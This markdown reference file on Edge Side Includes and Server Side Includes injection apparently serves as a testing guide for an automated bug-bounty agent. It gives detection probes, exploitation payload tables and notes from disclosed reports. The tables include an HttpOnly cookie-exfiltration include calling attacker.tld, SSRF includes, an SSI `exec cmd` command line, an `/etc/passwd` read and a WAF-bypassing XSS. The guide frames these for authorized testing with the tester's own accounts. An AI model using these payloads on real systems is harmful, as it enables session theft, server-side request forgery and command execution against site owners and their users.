---
name: esi_ssi_injection
description: Edge Side Includes and Server Side Includes injection — detecting surrogate/cache processing of reflected markup and turning it into SSRF, cookie theft (HttpOnly bypass), XSS filter bypass or command execution
---

# ESI and SSI Injection

Some caches and servers parse markup **in the response body** before it reaches
the browser: ESI tags (`<esi:include>`) in Varnish, Squid, Akamai, Fastly,
Cloudflare Workers-based setups, F5, Oracle Web Cache; SSI directives
(`<!--#exec -->`) in Apache/nginx/IIS `.shtml`. If user input is reflected into a
processed response, your markup executes at the edge or on the server.

## Attack surface

- Any reflected parameter or stored field on pages served through a cache/CDN, especially if responses carry `Surrogate-Control: content="ESI/1.0"` or the stack fingerprints as Varnish/Akamai/F5/Squid.
- `.shtml`, `.stm`, `.shtm` pages, legacy Apache sites with `Options +Includes`, error pages and templates that include request data.

## Detection — probe and signal

Inject into a reflected parameter and look at the **raw response** (not the
rendered page):

| Payload | Vulnerable signal |
|---|---|
| `x<esi:include src="https://<interactsh>/esi"/>y` | callback from the edge's IP, and/or `xy` with the tag stripped from the response |
| `x<!--esi-->y` | response shows `xy` (comment processed) — ESI parsing present even when includes are blocked |
| `<esi:vars>$(HTTP_USER_AGENT)</esi:vars>` / `$(HTTP_COOKIE)` | your UA/cookies echoed — variable expansion |
| `<!--#echo var="DATE_LOCAL" -->` | a date appears — SSI |
| `<!--#printenv -->` | environment variables |
| `<!--#include virtual="/etc/passwd" -->` / `file=` | file content (SSI) |
| `<!--#exec cmd="id" -->` | command output (SSI `exec` enabled) — critical |

Implementation capabilities differ (Akamai/ Fastly / Varnish / Squid support
different variables and whether `include` may reach third-party hosts). Use the
`<!--esi-->` probe first; it's harmless and confirms parsing.

## Exploitation (ESI)

| Goal | Payload |
|---|---|
| SSRF to internal hosts | `<esi:include src="http://internal-host/admin"/>` (included content returned to you) |
| Steal HttpOnly cookies of a victim who views a stored/reflected page | `<esi:include src="https://attacker.tld/?c=$(HTTP_COOKIE)"/>` (or `$url_encode($(HTTP_COOKIE))` on Akamai) |
| XSS filter bypass | `<scr<!--esi-->ipt>alert(1)</scr<!--esi-->ipt>` — WAF sees no `<script>`, edge outputs one |
| Header injection | `<!--esi $add_header('Location','https://attacker.tld') -->` (Akamai) |

Reference: `search_payload_reference(query="edge side inclusion", topic="ssi_injection")`.

## Proof standard

- Raw response showing the tag consumed (or the `<!--esi-->` collapse), plus an out-of-band callback from the target's edge for includes.
- Cookie theft: demonstrate with **your own** victim account visiting the crafted URL; your listener shows that account's HttpOnly cookie.
- SSI exec: one harmless command (`id`) — stop there.

## Anti-patterns

- Reporting reflected `<esi:include>` text that is returned verbatim (not processed).
- Assuming SSRF reach without seeing included content or a callback.
- Exfiltrating real users' cookies — test with your accounts only.

## Tells from disclosed reports

Only three reports in the library; one real ESI chain.

- **ESI variable expansion reads HttpOnly cookies back into the page.** `?ms=lol<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>lol` on an Oracle portal search parameter echoed the full cookie header (HttpOnly included) inside the search input; chained with a separate reflected XSS (`</title><svg/onload=...>` in another endpoint), a script fetched the ESI URL, parsed the input value with DOMParser and exfiltrated it, giving account takeover (DoD #1073780). Hunt the reflected `<input value=...>` and error-page echoes on legacy enterprise portals behind an ESI-capable cache; the cookie is returned to whoever the page serves, so you need a way to make the victim load the URL (reflected XSS, open redirect or an in-site fetch).
- **A reflected search term that is the sink, a second endpoint that is the delivery.** The ESI endpoint alone only shows your own cookie; show it for your own second account via the chained fetch.
- **SSI probe in a JSON profile field.** `<!--#config timefmt="A %B %d %Y %r"-->` in a `location` field of a POST saving profile info made the endpoint 500 and the settings page hang for that account (Semmle #413655); a DoD URL-based SSI injection was rated high with the "inject HTML or, in some cases, RCE" description (#192931). `#config` is the quietest probe: an error or changed date format proves parsing without `exec`. Rated low because only a DoS-like effect was shown, so go on to `#echo var="DATE_LOCAL"` (visible output) and `#include virtual` before reporting.
- Library is small and old: no payout is recorded for any of the three, so prove cookie or file read, not the parse alone.
